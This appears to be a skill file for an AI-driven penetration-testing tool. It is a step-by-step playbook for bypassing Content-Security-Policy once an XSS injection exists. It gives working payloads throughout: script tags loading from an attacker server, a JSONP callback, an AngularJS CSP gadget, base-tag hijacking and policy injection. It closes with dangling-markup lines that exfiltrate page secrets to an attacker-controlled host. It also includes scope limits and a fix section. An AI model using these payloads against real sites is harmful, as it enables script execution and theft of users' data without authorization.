---
name: csp-bypass
description: "Content-Security-Policy bypass. Use when an injected script is in the page but the browser blocks it: script-src, nonce, strict-dynamic, unsafe-inline, JSONP, base-uri, CSP errors in the console."
metadata:
  user-invocable: "true"
  credit: "written for osm"
---

# Getting past a Content-Security-Policy

Only useful when you already have an injection (xss) that is in the page raw but doesn't run. A weak policy without an injection is no finding.

Read it
- curl -sI URL | grep -i content-security ; also <meta http-equiv="Content-Security-Policy"> in the page. The console names the rule that blocked you.
- Report-Only blocks nothing: then something else stops you.
- Policies differ per page. The same injection on a page without one (an old page, an error page) needs no bypass. Look there first.
- Two policies: a script must pass both. Adding one never makes it weaker.
- For scripts look at script-src-elem, script-src-attr; if missing script-src; if missing default-src.

Go through this in order
1. 'unsafe-inline': inline code runs, unless a nonce, a hash or 'strict-dynamic' stands next to it. Then browsers ignore it.
2. * or https: : <script src="https://YOUR_SERVER/x.js"></script> . data: : <script src="data:,alert(1)"></script> (* alone doesn't allow data:).
3. 'self': a script from the site itself. An upload that is served as JavaScript (file-upload), a JSONP address
   <script src="/api/x?callback=alert(1)//"></script> , or a page that repeats your text as JavaScript.
4. Named hosts: cdn.jsdelivr.net and unpkg.com serve everybody's packages. Others may have JSONP or old libraries. An open redirect on a named
   host leads on to another path of a named host, because the path isn't checked after a redirect.
5. A named host has AngularJS 1.x, and there is no 'unsafe-eval':
   <script src="https://NAMED_HOST/angular.min.js"></script>
   <div ng-app ng-csp><input autofocus ng-focus="$event.composedPath()|orderBy:'[].constructor.from([1],alert)'"></div>
   {{constructor.constructor('alert(1)')()}} works only with 'unsafe-eval'.
6. A nonce: load the page three times. The same value, or a cached page: use it in your own <script nonce=...>.
7. A nonce and no base-uri: if a page script has a relative address, <base href="https://YOUR_SERVER/"> before it makes the browser load yours.
   This doesn't help against 'self' or a list of hosts: the new address is checked as well.
8. 'strict-dynamic': a script tag in your HTML isn't trusted, but one made by a trusted script is. Find page code that makes script tags from
   attributes or settings you can reach (dom-clobbering, prototype-pollution).
9. Your text is inside the policy itself (often in report-uri): add ;script-src-elem 'unsafe-inline' . A rule that is there already can't be
   changed this way, the first one counts.

Scripts stay blocked? Then show what HTML alone can do
- No form-action: a form that sends to you. css-injection if styles are allowed. A link or <meta http-equiv="refresh"> (open-redirect): the
  policy doesn't stop leaving the page.

Needs a real browser. Current Chrome or Firefox counts, a curl answer doesn't.

Proof
- The script ran with the site's real policy in place. In osm: prove_xss with {{osm}} where the JavaScript goes. Say which rule let it through.

Do not report
- No policy, 'unsafe-inline' without an injection, a missing object-src, the list of an online checker. They are advice, not bugs.

Fix
- First the injection. Then script-src 'nonce-RANDOM' 'strict-dynamic'; object-src 'none'; base-uri 'none', with a new nonce per answer.

## Also: dangling markup
- No script runs, but HTML lands before a secret: an open <img src='https://YOURS/? swallows the page up to the next quote (Chrome refuses such addresses with both a new line and <);
  <form action=https://YOURS><button>go</button><textarea name=d> without an end takes the rest; <base target=' puts it in window.name. Your own token as proof.
